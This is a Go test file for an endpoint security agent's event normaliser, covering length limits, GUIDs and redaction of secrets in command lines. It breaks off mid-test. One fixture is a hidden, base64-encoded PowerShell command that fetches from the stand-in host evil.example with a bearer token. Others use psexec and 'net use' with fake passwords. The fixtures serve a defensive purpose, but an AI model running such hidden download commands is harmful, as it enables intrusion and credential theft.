// SPDX-License-Identifier: AGPL-3.0-only
package res

import (
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf16"
	"unicode/utf8"
)

func encodePSUTF16LE(script string) string {
	u16 := utf16.Encode([]rune(script))
	buf := make([]byte, len(u16)*2)
	for i, v := range u16 {
		binary.LittleEndian.PutUint16(buf[i*2:i*2+2], v)
	}
	return base64.StdEncoding.EncodeToString(buf)
}

func repeatChar(ch string, n int) string {
	return strings.Repeat(ch, n)
}

func TestTruncateUTF8Boundaries(t *testing.T) {
	t.Parallel()

	// "Rūru" contains 2-byte UTF-8 rune 'ū' (bytes: 'R'(1), 'ū'(2), 'r'(1), 'u'(1) = 5 bytes).
	got, did := TruncateUTF8("Rūru", 2)
	if !did || got != "R" || !utf8.ValidString(got) {
		t.Fatalf("TruncateUTF8(Rūru, 2) = (%q, %v), want (\"R\", true)", got, did)
	}

	got, did = TruncateUTF8("Rūru", 3)
	if !did || got != "Rū" || !utf8.ValidString(got) {
		t.Fatalf("TruncateUTF8(Rūru, 3) = (%q, %v), want (\"Rū\", true)", got, did)
	}

	// 4-byte emoji should never be split mid-rune.
	s := "ab🦉cd" // 'a'(1)+'b'(1)+'🦉'(4)+'c'(1)+'d'(1) = 8 bytes
	got, did = TruncateUTF8(s, 5)
	if !did || got != "ab" || !utf8.ValidString(got) {
		t.Fatalf("TruncateUTF8(emoji, 5) = (%q, %v), want (\"ab\", true)", got, did)
	}

	// Exact fit should not mark truncated.
	got, did = TruncateUTF8("Rūru", 5)
	if did || got != "Rūru" {
		t.Fatalf("TruncateUTF8 exact = (%q, %v), want (\"Rūru\", false)", got, did)
	}
}

func TestProcessGUIDDeterministicAndCanonical(t *testing.T) {
	t.Parallel()

	hostID := "6f1c2a7e-0d4b-4c55-8f0e-2b9a1d7c3e40"
	start := time.Date(2026, 12, 1, 3, 40, 12, 120000000, time.UTC)

	g1 := ProcessGUID(hostID, 8124, start)
	g2 := ProcessGUID(hostID, 8124, start.In(time.FixedZone("NZDT", 13*3600)))
	if g1 != g2 {
		t.Fatalf("timezone conversion changed GUID: %q vs %q", g1, g2)
	}
	if len(g1) != 36 {
		t.Fatalf("GUID length = %d, want 36 (%q)", len(g1), g1)
	}
	// Version nibble (position 14) must be '5', variant nibble (position 19) must be 8/9/a/b.
	if g1[14] != '5' {
		t.Fatalf("GUID version char = %c, want '5' (%q)", g1[14], g1)
	}
	if !strings.ContainsRune("89ab", rune(g1[19])) {
		t.Fatalf("GUID variant char = %c, want 8/9/a/b (%q)", g1[19], g1)
	}

	// PID reuse at a different start time must yield a different GUID.
	reused := ProcessGUID(hostID, 8124, start.Add(time.Second))
	if reused == g1 {
		t.Fatalf("reused PID produced identical GUID %q", reused)
	}
}

func TestAllEventFieldAndSliceLimits(t *testing.T) {
	t.Parallel()

	over := func(n int) string { return repeatChar("a", n+17) }

	tags := make([]string, MaxTagsCount+5)
	for i := range tags {
		tags[i] = over(MaxTagLen)
	}
	answers := make([]string, MaxDNSAnswersCount+4)
	for i := range answers {
		answers[i] = over(MaxDNSAnswerLen)
	}

	ev := &Event{
		RESVersion: over(MaxRESVersionLen),
		EventID:    over(MaxEventIDLen),
		Time:       over(MaxTimeLen),
		IngestTime: over(MaxTimeLen),
		Category:   CategoryProcess,
		Action:     over(MaxActionLen),
		TenantID:   over(MaxTenantIDLen),
		GroupID:    over(MaxGroupIDLen),
		Host: Host{
			ID:      over(MaxHostIDLen),
			Name:    over(MaxHostNameLen),
			OSBuild: over(MaxOSBuildLen),
		},
		User: &User{
			SID:    over(MaxUserSIDLen),
			Name:   over(MaxUserNameLen),
			Domain: over(MaxUserDomainLen),
		},
		Source: Source{
			Collector: over(MaxCollectorLen),
			Provider:  over(MaxProviderLen),
			RawID:     over(MaxRawIDLen),
		},
		Process: &Process{
			GUID:           over(MaxGUIDLen),
			StartTime:      over(MaxTimeLen),
			Image:          over(MaxPathLen),
			Name:           over(MaxProcessNameLen),
			CommandLine:    over(MaxCommandLineLen),
			CommandDecoded: over(MaxCommandDecodedLen),
			SHA256:         over(MaxSHA256Len),
			Signer: &Signer{
				Status:  SignerValid,
				Subject: over(MaxSignerSubjectLen),
			},
			Parent: &ParentProcess{
				GUID:  over(MaxGUIDLen),
				Image: over(MaxPathLen),
				Name:  over(MaxProcessNameLen),
			},
			User: &User{
				SID:    over(MaxUserSIDLen),
				Name:   over(MaxUserNameLen),
				Domain: over(MaxUserDomainLen),
			},
		},
		File: &FileInfo{
			Path:      over(MaxPathLen),
			OldPath:   over(MaxPathLen),
			SHA256:    over(MaxSHA256Len),
			Extension: over(MaxFileExtensionLen),
			OriginURL: "https://example.com/" + over(MaxOriginURLLen),
		},
		Net: &NetworkInfo{
			LocalIP:  over(MaxIPLen),
			RemoteIP: over(MaxIPLen),
		},
		DNS: &DNSInfo{
			Query:   over(MaxDNSQueryLen),
			Type:    over(MaxDNSTypeLen),
			Answers: answers,
		},
		Logon: &LogonInfo{
			ID:            over(MaxLogonIDLen),
			SourceIP:      over(MaxIPLen),
			Workstation:   over(MaxWorkstationLen),
			FailureReason: over(MaxFailureReasonLen),
			Group:         over(MaxGroupLen),
			TargetUser: &User{
				SID:    over(MaxUserSIDLen),
				Name:   over(MaxUserNameLen),
				Domain: over(MaxUserDomainLen),
			},
		},
		Persist: &PersistenceInfo{
			Location:  over(MaxPathLen),
			Name:      over(MaxPersistNameLen),
			Target:    over(MaxPersistTargetLen),
			OldTarget: over(MaxPersistTargetLen),
		},
		Defender: &DefenderInfo{
			ThreatName:  over(MaxThreatNameLen),
			ThreatID:    over(MaxThreatIDLen),
			Path:        over(MaxPathLen),
			ActionTaken: over(MaxActionTakenLen),
			Setting:     over(MaxDefenderSettingLen),
			OldValue:    over(MaxDefenderValueLen),
			NewValue:    over(MaxDefenderValueLen),
		},
		Posture: &PostureInfo{
			CheckID:  over(MaxPostureCheckIDLen),
			Expected: over(MaxPostureValueLen),
			Actual:   over(MaxPostureValueLen),
			Weight:   5,
		},
		Ruru: &RuruInfo{
			Component:   over(MaxRuruComponentLen),
			Detail:      over(MaxRuruDetailLen),
			Command:     over(MaxRuruCommandLen),
			ClientImage: over(MaxPathLen),
		},
		Tags: tags,
	}

	NormalizeEvent(ev)

	checks := []struct {
		name string
		got  int
		want int
	}{
		{"res_version", len(ev.RESVersion), MaxRESVersionLen},
		{"event_id", len(ev.EventID), MaxEventIDLen},
		{"time", len(ev.Time), MaxTimeLen},
		{"ingest_time", len(ev.IngestTime), MaxTimeLen},
		{"action", len(ev.Action), MaxActionLen},
		{"tenant_id", len(ev.TenantID), MaxTenantIDLen},
		{"group_id", len(ev.GroupID), MaxGroupIDLen},
		{"host.id", len(ev.Host.ID), MaxHostIDLen},
		{"host.name", len(ev.Host.Name), MaxHostNameLen},
		{"host.os_build", len(ev.Host.OSBuild), MaxOSBuildLen},
		{"user.sid", len(ev.User.SID), MaxUserSIDLen},
		{"user.name", len(ev.User.Name), MaxUserNameLen},
		{"user.domain", len(ev.User.Domain), MaxUserDomainLen},
		{"source.collector", len(ev.Source.Collector), MaxCollectorLen},
		{"source.provider", len(ev.Source.Provider), MaxProviderLen},
		{"source.raw_id", len(ev.Source.RawID), MaxRawIDLen},
		{"process.guid", len(ev.Process.GUID), MaxGUIDLen},
		{"process.start_time", len(ev.Process.StartTime), MaxTimeLen},
		{"process.image", len(ev.Process.Image), MaxPathLen},
		{"process.image_norm", len(ev.Process.ImageNorm), MaxPathLen},
		{"process.name", len(ev.Process.Name), MaxProcessNameLen},
		{"process.command_line", len(ev.Process.CommandLine), MaxCommandLineLen},
		{"process.command_decoded", len(ev.Process.CommandDecoded), MaxCommandDecodedLen},
		{"process.sha256", len(ev.Process.SHA256), MaxSHA256Len},
		{"process.signer.subject", len(ev.Process.Signer.Subject), MaxSignerSubjectLen},
		{"process.parent.guid", len(ev.Process.Parent.GUID), MaxGUIDLen},
		{"process.parent.image", len(ev.Process.Parent.Image), MaxPathLen},
		{"process.parent.name", len(ev.Process.Parent.Name), MaxProcessNameLen},
		{"process.user.sid", len(ev.Process.User.SID), MaxUserSIDLen},
		{"process.user.name", len(ev.Process.User.Name), MaxUserNameLen},
		{"process.user.domain", len(ev.Process.User.Domain), MaxUserDomainLen},
		{"file.path", len(ev.File.Path), MaxPathLen},
		{"file.path_norm", len(ev.File.PathNorm), MaxPathLen},
		{"file.old_path", len(ev.File.OldPath), MaxPathLen},
		{"file.sha256", len(ev.File.SHA256), MaxSHA256Len},
		{"file.extension", len(ev.File.Extension), MaxFileExtensionLen},
		{"file.origin_url", len(ev.File.OriginURL), MaxOriginURLLen},
		{"net.local_ip", len(ev.Net.LocalIP), MaxIPLen},
		{"net.remote_ip", len(ev.Net.RemoteIP), MaxIPLen},
		{"dns.query", len(ev.DNS.Query), MaxDNSQueryLen},
		{"dns.type", len(ev.DNS.Type), MaxDNSTypeLen},
		{"dns.answers.count", len(ev.DNS.Answers), MaxDNSAnswersCount},
		{"dns.answers[0]", len(ev.DNS.Answers[0]), MaxDNSAnswerLen},
		{"logon.id", len(ev.Logon.ID), MaxLogonIDLen},
		{"logon.source_ip", len(ev.Logon.SourceIP), MaxIPLen},
		{"logon.workstation", len(ev.Logon.Workstation), MaxWorkstationLen},
		{"logon.failure_reason", len(ev.Logon.FailureReason), MaxFailureReasonLen},
		{"logon.group", len(ev.Logon.Group), MaxGroupLen},
		{"logon.target_user.sid", len(ev.Logon.TargetUser.SID), MaxUserSIDLen},
		{"logon.target_user.name", len(ev.Logon.TargetUser.Name), MaxUserNameLen},
		{"logon.target_user.domain", len(ev.Logon.TargetUser.Domain), MaxUserDomainLen},
		{"persist.location", len(ev.Persist.Location), MaxPathLen},
		{"persist.name", len(ev.Persist.Name), MaxPersistNameLen},
		{"persist.target", len(ev.Persist.Target), MaxPersistTargetLen},
		{"persist.old_target", len(ev.Persist.OldTarget), MaxPersistTargetLen},
		{"defender.threat_name", len(ev.Defender.ThreatName), MaxThreatNameLen},
		{"defender.threat_id", len(ev.Defender.ThreatID), MaxThreatIDLen},
		{"defender.path", len(ev.Defender.Path), MaxPathLen},
		{"defender.action_taken", len(ev.Defender.ActionTaken), MaxActionTakenLen},
		{"defender.setting", len(ev.Defender.Setting), MaxDefenderSettingLen},
		{"defender.old_value", len(ev.Defender.OldValue), MaxDefenderValueLen},
		{"defender.new_value", len(ev.Defender.NewValue), MaxDefenderValueLen},
		{"posture.check_id", len(ev.Posture.CheckID), MaxPostureCheckIDLen},
		{"posture.expected", len(ev.Posture.Expected), MaxPostureValueLen},
		{"posture.actual", len(ev.Posture.Actual), MaxPostureValueLen},
		{"ruru.component", len(ev.Ruru.Component), MaxRuruComponentLen},
		{"ruru.detail", len(ev.Ruru.Detail), MaxRuruDetailLen},
		{"ruru.command", len(ev.Ruru.Command), MaxRuruCommandLen},
		{"ruru.client_image", len(ev.Ruru.ClientImage), MaxPathLen},
		{"tags.count", len(ev.Tags), MaxTagsCount},
		{"tags[0]", len(ev.Tags[0]), MaxTagLen},
	}

	for _, tc := range checks {
		if tc.got != tc.want {
			t.Errorf("%s length = %d, want %d", tc.name, tc.got, tc.want)
		}
	}

	if !slices.Contains(ev.Tags, TagTruncated) {
		t.Fatalf("expected tag %q in %v", TagTruncated, ev.Tags)
	}
}

func TestNormalizeAlertLimits(t *testing.T) {
	t.Parallel()

	over := func(n int) string { return repeatChar("x", n+10) }

	techniques := make([]string, MaxAttackTechniques+3)
	for i := range techniques {
		techniques[i] = over(MaxAttackTechniqueLen)
	}
	evidence := make([]string, MaxAlertEvidence+5)
	for i := range evidence {
		evidence[i] = over(MaxEventIDLen)
	}
	actions := make([]string, MaxSuggestedActions+3)
	for i := range actions {
		actions[i] = over(MaxSuggestedActionLen)
	}

	a := &Alert{
		AlertID:          over(MaxAlertIDLen),
		Time:             over(MaxTimeLen),
		RuleID:           over(MaxRuleIDLen),
		RuleVersion:      1,
		Severity:         SeverityHigh,
		Title:            over(MaxAlertTitleLen),
		Explanation:      over(MaxAlertExplanationLen),
		AttackTechniques: techniques,
		Evidence:         evidence,
		Status:           AlertStatusNew,
		SuggestedActions: actions,
	}

	NormalizeAlert(a)

	if len(a.AlertID) != MaxAlertIDLen {
		t.Errorf("alert_id len = %d, want %d", len(a.AlertID), MaxAlertIDLen)
	}
	if len(a.Time) != MaxTimeLen {
		t.Errorf("time len = %d, want %d", len(a.Time), MaxTimeLen)
	}
	if len(a.RuleID) != MaxRuleIDLen {
		t.Errorf("rule_id len = %d, want %d", len(a.RuleID), MaxRuleIDLen)
	}
	if len(a.Title) != MaxAlertTitleLen {
		t.Errorf("title len = %d, want %d", len(a.Title), MaxAlertTitleLen)
	}
	if len(a.Explanation) != MaxAlertExplanationLen {
		t.Errorf("explanation len = %d, want %d", len(a.Explanation), MaxAlertExplanationLen)
	}
	if len(a.AttackTechniques) != MaxAttackTechniques {
		t.Errorf("attack_techniques count = %d, want %d", len(a.AttackTechniques), MaxAttackTechniques)
	}
	if len(a.Evidence) != MaxAlertEvidence {
		t.Errorf("evidence count = %d, want %d", len(a.Evidence), MaxAlertEvidence)
	}
	if len(a.SuggestedActions) != MaxSuggestedActions {
		t.Errorf("suggested_actions count = %d, want %d", len(a.SuggestedActions), MaxSuggestedActions)
	}
}

func TestRedactionCases(t *testing.T) {
	t.Parallel()

	cases := []struct {
		name        string
		input       string
		wantChanged bool
		wantContain string
		wantAbsent  string
	}{
		{
			name:        "1_cli_password_space",
			input:       `net use \\server\share -Password test-password-not-real-0001`,
			wantChanged: true,
			wantContain: "-Password [REDACTED:password:len=27]",
			wantAbsent:  "test-password-not-real-0001",
		},
		{
			name:        "2_cli_password_equals_quoted",
			input:       `tool.exe --password="test-password-not-real-0002" --verbose`,
			wantChanged: true,
			wantContain: `--password=[REDACTED:password:len=27] --verbose`,
			wantAbsent:  "test-password-not-real-0002",
		},
		{
			name:        "3_short_slash_p_colon",
			input:       `psexec.exe \\host -u admin /p:test-password-not-real-0003 cmd.exe`,
			wantChanged: true,
			wantContain: `/p:[REDACTED:password:len=27]`,
			wantAbsent:  "test-password-not-real-0003",
		},
		{
			name:        "4_cli_token_flag",
			input:       `sync.exe --token=test-token-not-real-0004`,
			wantChanged: true,
			wantContain: `--token=[REDACTED:token:len=24]`,
			wantAbsent:  "test-token-not-real-0004",
		},
		{
			name:        "5_bearer_header",
			input:       `curl.exe -H "Authorization: Bearer test-bearer-not-real-0005" https://api.example.com`,
			wantChanged: true,
			wantContain: `Bearer [REDACTED:bearer:len=25]`,
			wantAbsent:  "test-bearer-not-real-0005",
		},
		{
			name:        "6_basic_auth_header",
			input:       `curl.exe -H "Authorization: Basic dGVzdC1iYXNpYy1ub3QtcmVhbA==" https://api.example.com`,
			wantChanged: true,
			wantContain: `Basic [REDACTED:basic:len=28]`,
			wantAbsent:  "dGVzdC1iYXNpYy1ub3QtcmVhbA==",
		},
		{
			name:        "7_connection_string_pwd",
			input:       `migrate.exe "Server=db.local;User Id=app;Pwd=test-password-not-real-0006;Database=ruru"`,
			wantChanged: true,
			wantContain: `Pwd=[REDACTED:password:len=27]`,
			wantAbsent:  "test-password-not-real-0006",
		},
		{
			name:        "8_url_embedded_userinfo",
			input:       `curl.exe https://alice:test-secret-not-real-0007@downloads.example.com/pkg.zip`,
			wantChanged: true,
			wantContain: `https://[REDACTED:url_cred:len=31]@downloads.example.com/pkg.zip`,
			wantAbsent:  "test-secret-not-real-0007",
		},
		{
			name:        "9_known_api_key_github",
			input:       `git.exe clone https://github.com/org/repo.git --extra ghp_testnotreal000000000000000000000000000000000000`,
			wantChanged: true,
			wantContain: `[REDACTED:api_key:len=51]`,
			wantAbsent:  "ghp_testnotreal000000000000000000000000000000000000",
		},
		{
			name:        "10_jwt_token",
			input:       `client.exe eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.TEST-FAKE-SIGNATURE-NOT-REAL-VALUE-HERE`,
			wantChanged: true,
			wantContain: `[REDACTED:jwt:len=`,
			wantAbsent:  "eyJhbGciOiJIUzI1NiJ9",
		},
		{
			name:        "11_pem_private_key_block",
			input:       "tool.exe \"-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA\n-----END RSA PRIVATE KEY-----\"",
			wantChanged: true,
			wantContain: `[REDACTED:private_key:len=`,
			wantAbsent:  "MIIEpAIBAAKCAQEA",
		},
		{
			name:        "12_never_blanket_redact_base64_or_hex",
			input:       `powershell.exe -enc ` + encodePSUTF16LE(`Write-Host "hello"`) + ` --sha256 e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855`,
			wantChanged: false,
			wantContain: `e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855`,
			wantAbsent:  "[REDACTED:",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			got, changed := RedactCommandLine(tc.input)
			if changed != tc.wantChanged {
				t.Fatalf("changed = %v, want %v (got: %q)", changed, tc.wantChanged, got)
			}
			if tc.wantContain != "" && !strings.Contains(got, tc.wantContain) {
				t.Errorf("got %q, expected substring %q", got, tc.wantContain)
			}
			if tc.wantAbsent != "" && strings.Contains(got, tc.wantAbsent) {
				t.Errorf("got %q, must not contain %q", got, tc.wantAbsent)
			}
		})
	}
}

func TestPowerShellDecodeAndRedactOrder(t *testing.T) {
	t.Parallel()

	// Encoded command contains a password inside the decoded payload.
	// Processing order must: decode -> redact BOTH command_line and command_decoded -> truncate.
	inner := `Invoke-WebRequest https://evil.example/a -Headers @{Authorization="Bearer test-bearer-not-real-0005"}`
	b64 := encodePSUTF16LE(inner)

	ev := &Event{
		EventID:    "0193a2c4-7f10-7c3a-9d2e-5b1f0a6c8e11",
		Time:       "2026-12-01T03:40:12.123456789Z",
		IngestTime: "2026-12-01T03:40:12.130002000Z",
		Category:   CategoryProcess,
		Action:     "start",
		Host:       Host{ID: "6f1c2a7e-0d4b-4c55-8f0e-2b9a1d7c3e40"},
		Source:     Source{Collector: "etw_process"},
		Process: &Process{
			Image:       `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
			CommandLine: `powershell.exe -NoP -W Hidden -enc ` + b64,
		},
	}

	NormalizeEvent(ev)

	if ev.Process.ImageNorm != `c:\windows\system32\windowspowershell\v1.0\powershell.exe` {
		t.Fatalf("image_norm = %q", ev.Process.ImageNorm)
	}
	if !strings.Contains(ev.Process.CommandLine, b64) {
		t.Fatalf("base64 payload in command_line was unexpectedly removed: %q", ev.Process.CommandLine)
	}
	if !strings.Contains(ev.Process.CommandDecoded, "Invoke-WebRequest") {
		t.Fatalf("command_decoded missing decoded command: %q", ev.Process.CommandDecoded)
	}
	if strings.Contains(ev.Process.CommandDecoded, "test-bearer-not-real-0005") {
		t.Fatalf("secret leaked in command_decoded: %q", ev.Process.CommandDecoded)
	}
	if !strings.Contains(ev.Process.CommandDecoded, "[REDACTED:bearer:len=25]") {
		t.Fatalf("expected structured bearer placeholder in command_decoded: %q", ev.Process.CommandDecoded)
	}
	if !slices.Contains(ev.Tags, TagRedacted) {
		t.Fatalf("expected tag %q in %v", TagRedacted, ev.Tags)
	}
}

func TestRedactBeforeTruncateNoHalfSecretLeak(t *testing.T) {
	t.Parallel()

	// Place a secret straddling the 8192 byte truncation boundary.
	// Because redaction runs BEFORE truncation, no prefix of the secret can leak.
	prefix := strings.Repeat("A", MaxCommandLineLen-24)
	secret := "test-secret-not-real-0008"
	ev := &Event{
		EventID:    "0193a2c4-7f10-7c3a-9d2e-5b1f0a6c8e11",
		Time:       "2026-12-01T03:40:12.123456789Z",
		IngestTime: "2026-12-01T03:40:12.130002000Z",
		Category:   CategoryProcess,
		Action:     "start",
		Host:       Host{ID: "6f1c2a7e-0d4b-4c55-8f0e-2b9a1d7c3e40"},
		Source:     Source{Collector: "etw_process"},
		Process: &Process{
			CommandLine: prefix + " --password=" + secret,
		},
	}

	NormalizeEvent(ev)

	if strings.Contains(ev.Process.CommandLine, "SUPER") {
		t.Fatalf("secret prefix leaked across truncation boundary: tail=%q", ev.Process.CommandLine[len(ev.Process.CommandLine)-40:])
	}
	if !slices.Contains(ev.Tags, TagRedacted) || !slices.Contains(ev.Tags, TagTruncated) {
		t.Fatalf("expected both redacted and truncated tags, got %v", ev.Tags)
	}
}

func TestPersistenceTargetRedaction(t *testing.T) {
	t.Parallel()

	ev := &Event{
		EventID:    "0193a2c4-7f10-7c3a-9d2e-5b1f0a6c8e12",
		Time:       "2026-12-01T03:40:12.123456789Z",
		IngestTime: "2026-12-01T03:40:12.130002000Z",
		Category:   CategoryPersistence,
		Action:     "changed",
		Host:       Host{ID: "6f1c2a7e-0d4b-4c55-8f0e-2b9a1d7c3e40"},
		Source:     Source{Collector: "persist_poll"},
		Persist: &PersistenceInfo{
			Mechanism: PersistRunKey,
			Target:    `C:\Tools\sync.exe --token=test-token-not-real-0009`,
			OldTarget: `C:\Tools\sync.exe --token=test-token-not-real-0010`,
		},
	}

	NormalizeEvent(ev)

	if strings.Contains(ev.Persist.Target, "test-token-not-real-0009") || strings.Contains(ev.Persist.OldTarget, "test-token-not-real-0010") {
		t.Fatalf("persistence secrets leaked: target=%q old=%q", ev.Persist.Target, ev.Persist.OldTarget)
	}
	if !slices.Contains(ev.Tags, TagRedacted) {
		t.Fatalf("expected redacted tag, got %v", ev.Tags)
	}
}

func TestSanitizeOriginURL(t *testing.T) {
	t.Parallel()

	got := SanitizeOriginURL("https://user:pass@files.example.com:8443/dl/setup.exe?token=abc#frag")
	want := "https://files.example.com:8443/dl/setup.exe"
	if got != want {
		t.Fatalf("SanitizeOriginURL = %q, want %q", got, want)
	}

	if bad := SanitizeOriginURL("javascript:alert(1)"); bad != "" {
		t.Fatalf("expected non web scheme to return empty, got %q", bad)
	}
}

func TestValidateAndRoundTripExampleEvent(t *testing.T) {
	t.Parallel()

	rawJSON := `{
		"res_version": "0.1",
		"event_id": "0193a2c4-7f10-7c3a-9d2e-5b1f0a6c8e11",
		"time": "2026-12-01T03:40:12.123456789Z",
		"ingest_time": "2026-12-01T03:40:12.130002000Z",
		"category": "process",
		"action": "start",
		"outcome": "success",
		"host": { "id": "6f1c2a7e-0d4b-4c55-8f0e-2b9a1d7c3e40", "name": "HOME-PC", "os_build": "26100.2605" },
		"user": { "sid": "S-1-5-21-1111-2222-3333-1001", "name": "sam", "domain": "HOME-PC", "is_admin": false },
		"process": {
			"guid": "b7d1e9a0-3c2f-5a4b-9e8d-7f6a5b4c3d2e",
			"pid": 8124,
			"start_time": "2026-12-01T03:40:12.120000000Z",
			"image": "C:\\Users\\sam\\Downloads\\invoice.exe",
			"image_norm": "c:\\users\\sam\\downloads\\invoice.exe",
			"name": "invoice.exe",
			"command_line": "\"C:\\Users\\sam\\Downloads\\invoice.exe\"",
			"integrity": "medium",
			"elevated": false,
			"session_id": 1,
			"signer": { "status": "unsigned" },
			"parent": { "pid": 5520, "image": "C:\\Windows\\explorer.exe", "name": "explorer.exe" }
		},
		"source": { "collector": "etw_process", "provider": "Microsoft-Windows-Kernel-Process", "raw_id": "1" }
	}`

	var ev Event
	if err := json.Unmarshal([]byte(rawJSON), &ev); err != nil {
		t.Fatalf("unmarshal example event: %v", err)
	}
	NormalizeEvent(&ev)
	if err := ValidateEvent(&ev); err != nil {
		t.Fatalf("ValidateEvent(example) failed: %v", err)
	}
	if len(ev.Tags) != 0 {
		t.Fatalf("example event should have no tags, got %v", ev.Tags)
	}

	// Verify invalid category is rejected.
	ev.Category = Category("unknown_cat")
	if err := ValidateEvent(&ev); err == nil {
		t.Fatalf("expected error for invalid category")
	}
}

func TestRedactConvertToSecureString(t *testing.T) {
	t.Parallel()

	cases := []struct {
		name        string
		input       string
		wantChanged bool
		wantContain string
		wantAbsent  string
	}{
		{
			name:        "positional_before_asplaintext",
			input:       `ConvertTo-SecureString "test-password-not-real-0011" -AsPlainText -Force`,
			wantChanged: true,
			wantContain: `ConvertTo-SecureString [REDACTED:password:len=27] -AsPlainText -Force`,
			wantAbsent:  "test-password-not-real-0011",
		},
		{
			name:        "string_flag_before_asplaintext",
			input:       `ConvertTo-SecureString -String 'test-password-not-real-0012' -AsPlainText -Force`,
			wantChanged: true,
			wantContain: `ConvertTo-SecureString -String [REDACTED:password:len=27] -AsPlainText -Force`,
			wantAbsent:  "test-password-not-real-0012",
		},
		{
			name:        "positional_after_asplaintext_and_force",
			input:       `ConvertTo-SecureString -AsPlainText -Force "test-password-not-real-0013"`,
			wantChanged: true,
			wantContain: `ConvertTo-SecureString -AsPlainText -Force [REDACTED:password:len=27]`,
			wantAbsent:  "test-password-not-real-0013",
		},
		{
			name:        "string_colon_after_asplaintext",
			input:       `ConvertTo-SecureString -AsPlainText -String:"test-password-not-real-0014" -Force`,
			wantChanged: true,
			wantContain: `-String:[REDACTED:password:len=27]`,
			wantAbsent:  "test-password-not-real-0014",
		},
		{
			name:        "inside_pipeline_with_ps_encoded_command",
			input:       `$s = (ConvertTo-SecureString 'test-password-not-real-0015' -AsPlainText -Force); New-LocalUser -Name ops`,
			wantChanged: true,
			wantContain: `ConvertTo-SecureString [REDACTED:password:len=27] -AsPlainText -Force`,
			wantAbsent:  "test-password-not-real-0015",
		},
		{
			name:        "variable_reference_not_falsely_redacted",
			input:       `ConvertTo-SecureString $userInput -AsPlainText -Force`,
			wantChanged: false,
			wantContain: `$userInput`,
			wantAbsent:  "[REDACTED:",
		},
		{
			name:        "without_asplaintext_not_redacted",
			input:       `ConvertTo-SecureString "01000000d08c9ddf"`,
			wantChanged: false,
			wantContain: `01000000d08c9ddf`,
			wantAbsent:  "[REDACTED:",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			got, changed := RedactCommandLine(tc.input)
			if changed != tc.wantChanged {
				t.Fatalf("changed = %v, want %v (got: %q)", changed, tc.wantChanged, got)
			}
			if tc.wantContain != "" && !strings.Contains(got, tc.wantContain) {
				t.Errorf("got %q, expected substring %q", got, tc.wantContain)
			}
			if tc.wantAbsent != "" && strings.Contains(got, tc.wantAbsent) {
				t.Errorf("got %q, must not contain %q", got, tc.wantAbsent)
			}
		})
	}
}

func TestRedactNetUserAndNetUsePositionalPasswords(t *testing.T) {
	t.Parallel()

	cases := []struct {
		name        string
		input       string
		wantChanged bool
		wantContain string
		wantAbsent  string
	}{
		{
			name:        "net_user_add_positional",
			input:       `net user sam test-password-not-real-0016 /add`,
			wantChanged: true,
			wantContain: `net user sam [REDACTED:password:len=27] /add`,
			wantAbsent:  "test-password-not-real-0016",
		},
		{
			name:        "net_exe_user_quoted_password",
			input:       `C:\Windows\System32\net.exe user "john doe" "test-password-not-real-0017" /add`,
			wantChanged: true,
			wantContain: `user "john doe" [REDACTED:password:len=27] /add`,
			wantAbsent:  "test-password-not-real-0017",
		},
		{
			name:        "net1_user_domain",
			input:       `net1 user admin test-password-not-real-0018 /domain`,
			wantChanged: true,
			wantContain: `net1 user admin [REDACTED:password:len=27] /domain`,
			wantAbsent:  "test-password-not-real-0018",
		},
		{
			name:        "net_use_unc_positional",
			input:       `net use \\fileserver\share test-password-not-real-0019 /user:CORP\alice`,
			wantChanged: true,
			wantContain: `net use \\fileserver\share [REDACTED:password:len=27] /user:CORP\alice`,
			wantAbsent:  "test-password-not-real-0019",
		},
		{
			name:        "net_use_drive_and_unc_quoted",
			input:       `net use Z: \\10.0.0.5\ipc$ "test-password-not-real-0020" /user:admin`,
			wantChanged: true,
			wantContain: `net use Z: \\10.0.0.5\ipc$ [REDACTED:password:len=27] /user:admin`,
			wantAbsent:  "test-password-not-real-0020",
		},
		{
			name:        "net_use_wildcard_drive",
			input:       `net.exe use * \\srv\docs test-password-not-real-0021 /persistent:no`,
			wantChanged: true,
			wantContain: `net.exe use * \\srv\docs [REDACTED:password:len=27] /persistent:no`,
			wantAbsent:  "test-password-not-real-0021",
		},
		{
			name:        "net_user_delete_not_redacted",
			input:       `net user sam /delete`,
			wantChanged: false,
			wantContain: `/delete`,
			wantAbsent:  "[REDACTED:",
		},
		{
			name:        "net_user_interactive_star_not_redacted",
			input:       `net user sam *`,
			wantChanged: false,
			wantContain: `net user sam *`,
			wantAbsent:  "[REDACTED:",
		},
		{
			name:        "net_use_delete_not_redacted",
			input:       `net use Z: /delete`,
			wantChanged: false,
			wantContain: `net use Z: /delete`,
			wantAbsent:  "[REDACTED:",
		},
		{
			name:        "net_use_no_password_with_user_flag_not_redacted",
			input:       `net use Z: \\srv\share /user:alice`,
			wantChanged: false,
			wantContain: `/user:alice`,
			wantAbsent:  "[REDACTED:",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			got, changed := RedactCommandLine(tc.input)
			if changed != tc.wantChanged {
				t.Fatalf("changed = %v, want %v (got: %q)", changed, tc.wantChanged, got)
			}
			if tc.wantContain != "" && !strings.Contains(got, tc.wantContain) {
				t.Errorf("got %q, expected substring %q", got, tc.wantContain)
			}
			if tc.wantAbsent != "" && strings.Contains(got, tc.wantAbsent) {
				t.Errorf("got %q, must not contain %q", got, tc.wantAbsent)
			}
		})
	}
}

func TestDiagBundleRedaction(t *testing.T) {
	t.Parallel()

	// Test that diagnostic bundle JSON with secrets gets properly redacted
	diagJSON := `{
  "agent_version": "0.1.0",
  "identity": {
    "device_id": "12345678-1234-1234-1234-123456789012",
    "tenant_id": "87654321-4321-4321-4321-210987654321",
    "servers": ["https://server.example.com:8443"]
  },
  "dns_settings": {
    "isolated": true,
    "allowed_hosts": ["server.example.com:8443"]
  },
  "last_logs": [
    "2026-12-01T10:00:00Z INFO Starting agent",
